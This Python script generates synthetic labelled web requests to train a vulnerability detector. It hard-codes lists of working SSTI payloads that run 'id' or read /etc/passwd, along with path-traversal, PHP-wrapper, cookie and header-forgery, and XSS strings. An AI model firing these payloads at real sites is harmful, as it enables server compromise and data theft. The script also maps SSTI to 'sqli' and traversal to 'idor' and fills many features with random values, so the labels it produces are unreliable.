import json
import random
import re
import os
from datetime import datetime
from urllib.parse import quote

random.seed(42)

REPORT_PATH = "reports/ditznesia_full_active.md"
OUTPUT_PATH = "datasets/learned_patterns.json"
TARGET_SAMPLES = 1000

PARAM_NAMES = [
    "level", "message", "return_url", "admin", "format", "id", "goto",
    "discount", "keyword", "uid", "url", "next", "privilege", "user_id",
    "order_id", "access", "ping", "account", "desc", "page", "q", "search",
    "callback", "redirect", "target", "file", "path", "name", "type", "action",
    "cmd", "input", "data", "val", "ref", "token", "session", "lang", "theme",
    "debug", "test", "env", "config", "mode", "version", "api_key", "secret"
]

SSTI_PAYLOADS = {
    "jinja2": [
        "{{7*7}}", "{{config}}", "{{self.__class__.__mro__[1].__subclasses__()}}",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "{{lipsum.__globals__['os'].popen('id').read()}}",
        "{{cycler.__init__.__globals__.os.popen('id').read()}}",
        "{{''.__class__.__mro__[1].__subclasses__()[int('40')]('/etc/passwd').read()}}",
    ],
    "twig": [
        "{{7*7}}", "{{_self.env}}", "{{_self}}",
        "{{['id']|filter('system')}}",
        "{{_self.env.getFilter('system')('id')}}",
        "{{['cat /etc/passwd']|filter('system')}}",
    ],
    "freemarker": [
        "${7*7}", "<#assign ex='freemarker.template.utility.Execute'?new()> ${ex('id')}",
        "${'freemarker.template.utility.Execute'?new()('id')}",
        "<#assign objectConstructor='freemarker.template.utility.ObjectConstructor'?new()>",
        "${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd')}",
    ],
    "velocity": [
        "#set($s='')", "#set($s=$s.getClass().forName('java.lang.Runtime'))",
        "#set($runtime=$s.getRuntime())", "$runtime.exec('id')",
        "#set($proc=$runtime.exec('id'))",
        "#set($null=$proc.waitFor())",
        "${7*7}", "#set($x=7*7)${x}",
    ],
    "erb": [
        "<%= 7*7 %>", "<%= system('id') %>", "<%= `id` %>",
        "<%= File.open('/etc/passwd').read %>",
        "<%= IO.popen('id').read %>",
        "<%= eval('7*7') %>",
    ],
    "pug": [
        "#{7*7}", "#{global.process.mainModule.require('child_process').execSync('id')}",
        "#{JSON.stringify(global.process)}",
        "= 7*7",
        "- var x = global.process.mainModule.require('child_process').execSync('id')",
    ],
}

HEADER_INJECTION_PAYLOADS = {
    "Host": ["evil.com", "attacker.com", "localhost", "127.0.0.1", "internal-service.local", "admin.internal"],
    "X-Forwarded-Host": ["evil.com", "attacker.com", "localhost", "malicious.site"],
    "X-Forwarded-For": ["127.0.0.1", "10.0.0.1", "192.168.1.1", "::1", "0.0.0.0", "169.254.169.254"],
    "X-Real-IP": ["127.0.0.1", "10.0.0.1", "192.168.1.1"],
    "X-Original-URL": ["/admin", "/admin/dashboard", "/internal", "/api/internal"],
    "X-Rewrite-URL": ["/admin", "/admin/users", "/internal/config"],
    "Referer": ["https://evil.com", "https://attacker.com", "javascript:alert(1)"],
    "X-Custom-IP-Authorization": ["127.0.0.1", "10.0.0.1"],
    "X-Forwarded-Proto": ["https", "http"],
    "Client-IP": ["127.0.0.1", "10.0.0.1"],
    "True-Client-IP": ["127.0.0.1", "10.0.0.1"],
}

DANGEROUS_METHODS = ["OPTIONS", "PUT", "DELETE", "PATCH", "TRACE", "CONNECT", "PROPFIND", "MKCOL", "COPY", "MOVE"]

COOKIE_PAYLOADS = [
    "session=admin", "session=1", "admin=true", "role=admin", "role=superadmin",
    "user_id=1", "authenticated=1", "is_admin=true", "debug=true", "token=fake",
    "session_id=../../../etc/passwd", "lang=../../../etc/passwd",
    "user={'admin': true, 'role': 'root'}", "preferences={\"theme\":\"../../etc/passwd\"}",
    "auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhZG1pbiI6dHJ1ZX0.fake",
    "remember_token=../../admin", "redirect_url=http://evil.com",
    "csrf_token=none", "XDEBUG_SESSION=PHPSTORM", "debug=1",
]

PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd", "..%252f..%252f..%252fetc%252fpasswd",
    "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "..\\..\\..\\etc\\passwd", "..%5c..%5c..%5cetc%5cpasswd",
    "/etc/passwd%00", "....\\\\....\\\\etc\\\\passwd",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd", "..%00/..%00/..%00/etc/passwd",
    "..;/..;/..;/etc/passwd", "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://input", "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+",
    "file:///etc/passwd", "expect://id",
    "/proc/self/environ", "/proc/self/cmdline",
]


def parse_report(path):
    with open(path, "r", encoding="utf-8") as f:
        content = f.read()
    findings = []
    pattern = r"###\s+\d+\.\s+\[(\w+)\]\s+(\w+)\s*\n\s*-\s*\*\*Detail:\*\*\s*(.+?)\n\s*-\s*\*\*URL:\*\*\s*(.+?)\n\s*-\s*\*\*Confidence:\*\*\s*(\d+)%"
    for m in re.finditer(pattern, content):
        findings.append({
            "severity": m.group(1),
            "type": m.group(2),
            "detail": m.group(3),
            "url": m.group(4),
            "confidence": int(m.group(5)),
        })
    return findings


def gen_url(base_domain="https://example.com"):
    path_segments = random.choice([
        "", "/", "/index", "/api", "/admin", "/login", "/search", "/profile",
        "/dashboard", "/api/v1", "/api/v2", "/user", "/settings", "/page",
        "/product", "/item", "/view", "/show", "/edit", "/create", "/delete",
    ])
    return base_domain + path_segments


def gen_features_dict(vuln_type, url, features_override=None):
    url_length = len(url)
    path = url.split("?")[0].split("//")[-1].split("/", 1)[-1] if "/" in url.split("//")[-1] else ""
    path_depth = path.count("/") if path else 0
    has_query = 1 if "?" in url else 0
    params = url.split("?")[1] if "?" in url else ""
    num_params = params.count("=") if params else 0
    has_id_param = 1 if re.search(r'[?&](id|user_id|order_id|item_id|uid|pid)=', url) else 0
    has_encoded_chars = 1 if "%" in url else 0
    special_chars = sum(1 for c in url if c in '{}[]<>|\\^`"\'')
    special_char_ratio = round(special_chars / max(url_length, 1), 4)
    s = set(url.lower())
    url_entropy = round(-sum((url.lower().count(c) / max(url_length, 1)) *
                             __import__('math').log2(url.lower().count(c) / max(url_length, 1))
                             for c in s), 4)
    sensitive_path_match = 1 if re.search(r'(admin|config|env|debug|internal|backup|\.git|\.env|phpinfo)', url, re.I) else 0

    base = {
        "url_length": url_length,
        "path_depth": path_depth,
        "has_query": has_query,
        "num_params": max(num_params, random.randint(0, 3)),
        "has_id_param": has_id_param,
        "has_file_extension": 1 if re.search(r'\.\w{2,4}(\?|$)', url) else 0,
        "is_api_endpoint": 1 if "/api/" in url else 0,
        "is_php": 1 if ".php" in url else 0,
        "has_encoded_chars": has_encoded_chars,
        "special_char_ratio": special_char_ratio,
        "url_entropy": max(url_entropy, 3.0),
        "sensitive_path_match": sensitive_path_match,
        "num_headers": random.randint(8, 25),
        "missing_security_headers": random.randint(0, 6),
        "missing_security_ratio": round(random.uniform(0.0, 0.6), 2),
        "has_server_header": random.choice([0, 1]),
        "server_version_disclosed": random.choice([0, 1]),
        "has_x_powered_by": random.choice([0, 1]),
        "powered_by_discloses_tech": random.choice([0, 1]),
        "has_cors": random.choice([0, 1]),
        "cors_wildcard": random.choice([0, 1]),
        "cors_null_allowed": random.choice([0, 1]),
        "cors_allows_auth_header": random.choice([0, 1]),
        "has_hsts": random.choice([0, 1]),
        "has_csp": random.choice([0, 1]),
        "has_x_frame_options": random.choice([0, 1]),
        "has_x_content_type": random.choice([0, 1]),
        "has_referrer_policy": random.choice([0, 1]),
        "cookie_flags_score": round(random.uniform(0.0, 1.0), 2),
        "missing_header_list": "",
        "body_length": random.randint(500, 500000),
        "body_entropy": round(random.uniform(3.5, 5.5), 4),
        "num_xss_patterns": random.randint(0, 30),
        "num_sqli_patterns": random.randint(0, 10),
        "num_js_danger_patterns": random.randint(0, 20),
        "num_api_endpoints_found": random.randint(0, 10),
        "num_forms": random.randint(0, 5),
        "num_inputs": random.randint(0, 15),
        "num_scripts": random.randint(0, 20),
        "num_iframes": random.randint(0, 3),
        "has_csrf_token": random.choice([0, 1]),
        "error_info_leaks": random.randint(0, 5),
        "emails_found": random.randint(0, 5),
        "ips_found": random.randint(0, 5),
        "phones_found": random.randint(0, 5),
        "comments_with_info": random.randint(0, 3),
        "num_comments": random.randint(0, 10),
        "has_password_field": random.choice([0, 1]),
        "has_file_upload": random.choice([0, 1]),
        "has_hidden_inputs": random.choice([0, 1]),
        "inline_event_handlers": random.randint(0, 30),
        "external_resources": random.randint(0, 50),
        "base64_strings": random.randint(0, 100),
        "status_code": random.choice([200, 301, 302, 403, 500]),
        "is_success": 0,
        "is_redirect": 0,
        "is_client_error": 0,
        "is_server_error": 0,
        "response_time_ms": round(random.uniform(50, 3000), 2),
        "is_json": 0,
        "is_html": 1,
        "body_size_kb": round(random.uniform(1, 500), 2),
        "has_mx": 0,
        "has_spf": 0,
        "has_dmarc": 0,
        "has_dkim": 0,
        "has_txt": 0,
        "num_a_records": 0,
        "num_cname_records": 0,
        "domain_age_days": random.randint(0, 3650),
        "has_wildcard_cert": random.choice([0, 1]),
    }

    sc = base["status_code"]
    base["is_success"] = 1 if 200 <= sc < 300 else 0
    base["is_redirect"] = 1 if 300 <= sc < 400 else 0
    base["is_client_error"] = 1 if 400 <= sc < 500 else 0
    base["is_server_error"] = 1 if 500 <= sc < 600 else 0

    if vuln_type == "ssti":
        base["num_xss_patterns"] = random.randint(5, 30)
        base["error_info_leaks"] = random.randint(1, 5)
        base["missing_security_headers"] = random.randint(2, 6)
        base["missing_security_ratio"] = round(random.uniform(0.2, 0.6), 2)
    elif vuln_type == "header_injection":
        base["cors_wildcard"] = 1
        base["cors_null_allowed"] = random.choice([0, 1])
        base["missing_security_headers"] = random.randint(2, 5)
    elif vuln_type == "method_allowed":
        base["missing_security_headers"] = random.randint(1, 5)
        base["has_cors"] = 1
    elif vuln_type == "cookie_bypass":
        base["cookie_flags_score"] = round(random.uniform(0.0, 0.4), 2)
        base["has_hsts"] = random.choice([0, 1])
    elif vuln_type == "path_traversal":
        base["has_encoded_chars"] = 1
        base["special_char_ratio"] = round(random.uniform(0.05, 0.15), 4)
        base["error_info_leaks"] = random.randint(1, 5)

    if features_override:
        base.update(features_override)

    return base


VULN_TYPE_TO_LABEL = {
    "ssti": "sqli",
    "header_injection": "cors_misconfig",
    "method_allowed": "misconfig",
    "cookie_bypass": "session_fixation",
    "path_traversal": "idor",
    "ssti_xss": "xss",
}

VULN_TYPE_TO_VULNS = {
    "ssti": ["sqli", "misconfig"],
    "header_injection": ["cors_misconfig", "misconfig"],
    "method_allowed": ["misconfig"],
    "cookie_bypass": ["session_fixation", "auth_bypass"],
    "path_traversal": ["idor", "info_leak"],
    "ssti_xss": ["xss", "sqli"],
}


def gen_headers(vuln_type):
    headers = {
        "Date": datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT"),
        "Content-Type": random.choice(["text/html; charset=utf-8", "application/json", "text/html"]),
        "Connection": "keep-alive",
        "Server": random.choice(["nginx", "Apache", "nginx/1.18.0", "Apache/2.4.41", "cloudflare", "gunicorn", ""]),
        "X-Powered-By": random.choice(["", "PHP/7.4", "Express", "ASP.NET", ""]),
    }
    if vuln_type == "header_injection":
        headers["Access-Control-Allow-Origin"] = "*"
        headers["Access-Control-Allow-Headers"] = "*"
    if vuln_type == "cookie_bypass":
        headers["Set-Cookie"] = random.choice([
            "session=abc123; Path=/",
            "session=abc123; Path=/; HttpOnly",
            "token=xyz; Path=/; SameSite=None",
            "sid=abc; Path=/",
        ])
    else:
        if random.random() > 0.5:
            headers["Set-Cookie"] = random.choice([
                "session=abc123; Path=/; Secure; HttpOnly; SameSite=Strict",
                "token=xyz; Path=/; Secure; HttpOnly",
            ])
    return headers


def gen_body(vuln_type, payload):
    bodies = [
        "<!DOCTYPE html><html><head><title>Page</title></head><body><h1>Welcome</h1><p>Content</p></body></html>",
        "<!DOCTYPE html><html><head><title>Login</title></head><body><form method='post'><input name='user'><input type='password' name='pass'><button>Login</button></form></body></html>",
        "<!DOCTYPE html><html><head><title>Search</title></head><body><form><input name='q'><button>Search</button></form><div>Results</div></body></html>",
        "<!DOCTYPE html><html><head><title>Dashboard</title></head><body><h1>Admin Panel</h1><div>Stats</div></body></html>",
        "<html><head><title>API</title></head><body><pre>{\"status\": \"ok\", \"data\": []}</pre></body></html>",
        "<!DOCTYPE html><html><head><title>Error</title></head><body><h1>500 Internal Server Error</h1><pre>Traceback (most recent call last): ...</pre></body></html>",
    ]
    return random.choice(bodies)


def gen_url_with_ssti(param, engine):
    base = gen_url()
    payload = random.choice(SSTI_PAYLOADS[engine])
    sep = "&" if "?" in base else "?"
    return f"{base}{sep}{param}={quote(payload)}", payload


def gen_url_with_header_injection(header, value):
    return gen_url(), f"Header: {header}: {value}"


def gen_url_with_method(method):
    return gen_url(), f"Method: {method}"


def gen_url_with_cookie(cookie):
    return gen_url(), f"Cookie: {cookie}"


def gen_url_with_path_traversal(payload):
    base = gen_url()
    sep = "&" if "?" in base else "?"
    param = random.choice(["file", "path", "page", "include", "template", "lang", "resource", "doc", "read", "load"])
    return f"{base}{sep}{param}={quote(payload)}", payload


def generate_sample_ssti(sample_id):
    engine = random.choice(list(SSTI_PAYLOADS.keys()))
    param = random.choice(PARAM_NAMES)
    url, payload = gen_url_with_ssti(param, engine)
    label = VULN_TYPE_TO_LABEL["ssti"]
    features = gen_features_dict("ssti", url)
    features["has_query"] = 1
    features["num_params"] = max(features["num_params"], 1)
    features["has_encoded_chars"] = 1 if "%" in url else features["has_encoded_chars"]
    status = random.choice([200, 200, 200, 500])
    features["status_code"] = status
    features["is_success"] = 1 if status == 200 else 0
    features["is_server_error"] = 1 if status >= 500 else 0
    return {
        "url": url,
        "headers": gen_headers("ssti"),
        "body": gen_body("ssti", payload),
        "status_code": status,
        "response_time": round(random.uniform(0.05, 3.0), 6),
        "content_type": "text/html; charset=utf-8",
        "label": label,
        "vuln_types": VULN_TYPE_TO_VULNS["ssti"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
        "injected_payload": payload,
        "template_engine": engine,
        "injection_param": param,
    }


def generate_sample_header_injection(sample_id):
    header = random.choice(list(HEADER_INJECTION_PAYLOADS.keys()))
    value = random.choice(HEADER_INJECTION_PAYLOADS[header])
    url, payload = gen_url_with_header_injection(header, value)
    label = VULN_TYPE_TO_LABEL["header_injection"]
    features = gen_features_dict("header_injection", url)
    status_before = 200
    status_after = random.choice([301, 302, 403, 400])
    features["status_code"] = status_after
    features["is_success"] = 0
    features["is_redirect"] = 1 if 300 <= status_after < 400 else 0
    features["is_client_error"] = 1 if 400 <= status_after < 500 else 0
    return {
        "url": url,
        "headers": gen_headers("header_injection"),
        "body": gen_body("header_injection", payload),
        "status_code": status_after,
        "response_time": round(random.uniform(0.05, 2.0), 6),
        "content_type": "text/html; charset=utf-8",
        "label": label,
        "vuln_types": VULN_TYPE_TO_VULNS["header_injection"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
        "injected_header": header,
        "injected_value": value,
        "status_change": f"{status_before}->{status_after}",
    }


def generate_sample_method_allowed(sample_id):
    method = random.choice(DANGEROUS_METHODS)
    url, payload = gen_url_with_method(method)
    label = VULN_TYPE_TO_LABEL["method_allowed"]
    features = gen_features_dict("method_allowed", url)
    features["status_code"] = random.choice([200, 201, 204, 405])
    features["is_success"] = 1 if features["status_code"] < 300 else 0
    return {
        "url": url,
        "headers": gen_headers("method_allowed"),
        "body": gen_body("method_allowed", payload),
        "status_code": features["status_code"],
        "response_time": round(random.uniform(0.05, 2.0), 6),
        "content_type": "text/html; charset=utf-8",
        "label": label,
        "vuln_types": VULN_TYPE_TO_VULNS["method_allowed"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
        "allowed_method": method,
    }


def generate_sample_cookie_bypass(sample_id):
    cookie = random.choice(COOKIE_PAYLOADS)
    url, payload = gen_url_with_cookie(cookie)
    label = VULN_TYPE_TO_LABEL["cookie_bypass"]
    features = gen_features_dict("cookie_bypass", url)
    features["cookie_flags_score"] = round(random.uniform(0.0, 0.3), 2)
    status = random.choice([200, 200, 302, 403])
    features["status_code"] = status
    features["is_success"] = 1 if status == 200 else 0
    return {
        "url": url,
        "headers": gen_headers("cookie_bypass"),
        "body": gen_body("cookie_bypass", payload),
        "status_code": status,
        "response_time": round(random.uniform(0.05, 2.0), 6),
        "content_type": "text/html; charset=utf-8",
        "label": label,
        "vuln_types": VULN_TYPE_TO_VULNS["cookie_bypass"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
        "cookie_payload": cookie,
    }


def generate_sample_path_traversal(sample_id):
    payload = random.choice(PATH_TRAVERSAL_PAYLOADS)
    url, injected = gen_url_with_path_traversal(payload)
    label = VULN_TYPE_TO_LABEL["path_traversal"]
    features = gen_features_dict("path_traversal", url)
    features["has_query"] = 1
    features["num_params"] = max(features["num_params"], 1)
    features["has_encoded_chars"] = 1
    status = random.choice([200, 200, 403, 404, 500])
    features["status_code"] = status
    features["is_success"] = 1 if status == 200 else 0
    features["is_client_error"] = 1 if 400 <= status < 500 else 0
    features["is_server_error"] = 1 if status >= 500 else 0
    return {
        "url": url,
        "headers": gen_headers("path_traversal"),
        "body": gen_body("path_traversal", payload),
        "status_code": status,
        "response_time": round(random.uniform(0.05, 3.0), 6),
        "content_type": random.choice(["text/html; charset=utf-8", "text/plain", "application/octet-stream"]),
        "label": label,
        "vuln_types": VULN_TYPE_TO_VULNS["path_traversal"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
        "traversal_payload": payload,
    }


def generate_sample_ssti_xss(sample_id):
    param = random.choice(PARAM_NAMES)
    payloads_xss = [
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>", "'\"><script>alert(document.cookie)</script>",
        "javascript:alert(1)", "<iframe src=javascript:alert(1)>",
        "<body onload=alert(1)>", "<input onfocus=alert(1) autofocus>",
        "<details open ontoggle=alert(1)>", "<marquee onstart=alert(1)>",
    ]
    payload = random.choice(payloads_xss)
    base = gen_url()
    sep = "&" if "?" in base else "?"
    url = f"{base}{sep}{param}={quote(payload)}"
    label = "xss"
    features = gen_features_dict("ssti_xss", url)
    features["has_query"] = 1
    features["num_params"] = max(features["num_params"], 1)
    features["num_xss_patterns"] = random.randint(5, 30)
    features["has_encoded_chars"] = 1
    status = 200
    features["status_code"] = status
    features["is_success"] = 1
    return {
        "url": url,
        "headers": gen_headers("ssti"),
        "body": gen_body("ssti", payload),
        "status_code": status,
        "response_time": round(random.uniform(0.05, 2.0), 6),
        "content_type": "text/html; charset=utf-8",
        "label": label,
        "vuln_types": ["xss"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
        "xss_payload": payload,
        "injection_param": param,
    }


def generate_secure_sample(sample_id):
    url = gen_url()
    features = gen_features_dict("secure", url)
    features["missing_security_headers"] = 0
    features["missing_security_ratio"] = 0.0
    features["has_hsts"] = 1
    features["has_csp"] = 1
    features["has_x_frame_options"] = 1
    features["has_x_content_type"] = 1
    features["has_referrer_policy"] = 1
    features["cookie_flags_score"] = 1.0
    features["cors_wildcard"] = 0
    features["cors_null_allowed"] = 0
    features["error_info_leaks"] = 0
    features["num_xss_patterns"] = 0
    features["num_sqli_patterns"] = 0
    features["status_code"] = 200
    features["is_success"] = 1
    features["is_redirect"] = 0
    features["is_client_error"] = 0
    features["is_server_error"] = 0
    return {
        "url": url,
        "headers": {
            "Date": datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT"),
            "Content-Type": "text/html; charset=utf-8",
            "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
            "Content-Security-Policy": "default-src 'self'",
            "X-Frame-Options": "DENY",
            "X-Content-Type-Options": "nosniff",
            "Referrer-Policy": "strict-origin-when-cross-origin",
            "X-XSS-Protection": "1; mode=block",
            "Connection": "keep-alive",
        },
        "body": "<!DOCTYPE html><html><head><title>Safe Page</title></head><body><h1>Welcome</h1></body></html>",
        "status_code": 200,
        "response_time": round(random.uniform(0.05, 1.0), 6),
        "content_type": "text/html; charset=utf-8",
        "label": "secure",
        "vuln_types": ["secure"],
        "collected_at": datetime.utcnow().isoformat(),
        "features_dict": features,
    }


def main():
    print("[*] Parsing report...")
    findings = parse_report(REPORT_PATH)
    print(f"    Found {len(findings)} findings in report")

    vuln_counts = {}
    for f in findings:
        vuln_counts[f["type"]] = vuln_counts.get(f["type"], 0) + 1
    for vtype, count in vuln_counts.items():
        print(f"    - {vtype}: {count}")

    print(f"\n[*] Generating {TARGET_SAMPLES} synthetic training samples...")

    samples = []
    sample_id = 0

    distribution = {
        "ssti": 300,
        "header_injection": 120,
        "method_allowed": 100,
        "cookie_bypass": 120,
        "path_traversal": 150,
        "ssti_xss": 110,
        "secure": 100,
    }

    generators = {
        "ssti": generate_sample_ssti,
        "header_injection": generate_sample_header_injection,
        "method_allowed": generate_sample_method_allowed,
        "cookie_bypass": generate_sample_cookie_bypass,
        "path_traversal": generate_sample_path_traversal,
        "ssti_xss": generate_sample_ssti_xss,
        "secure": generate_secure_sample,
    }

    for vuln_type, count in distribution.items():
        gen_func = generators[vuln_type]
        for i in range(count):
            sample = gen_func(sample_id)
            samples.append(sample)
            sample_id += 1

    random.shuffle(samples)

    os.makedirs(os.path.dirname(OUTPUT_PATH), exist_ok=True)
    with open(OUTPUT_PATH, "w", encoding="utf-8") as f:
        json.dump(samples, f, indent=2, ensure_ascii=False)

    print(f"\n[+] Generated {len(samples)} samples")
    print(f"[+] Saved to {OUTPUT_PATH}")

    print("\n[*] Distribution:")
    label_counts = {}
    for s in samples:
        lbl = s["label"]
        label_counts[lbl] = label_counts.get(lbl, 0) + 1
    for lbl, cnt in sorted(label_counts.items()):
        print(f"    {lbl}: {cnt}")

    file_size = os.path.getsize(OUTPUT_PATH)
    print(f"\n[*] File size: {file_size / 1024:.1f} KB")
    print("[+] Done!")


if __name__ == "__main__":
    main()
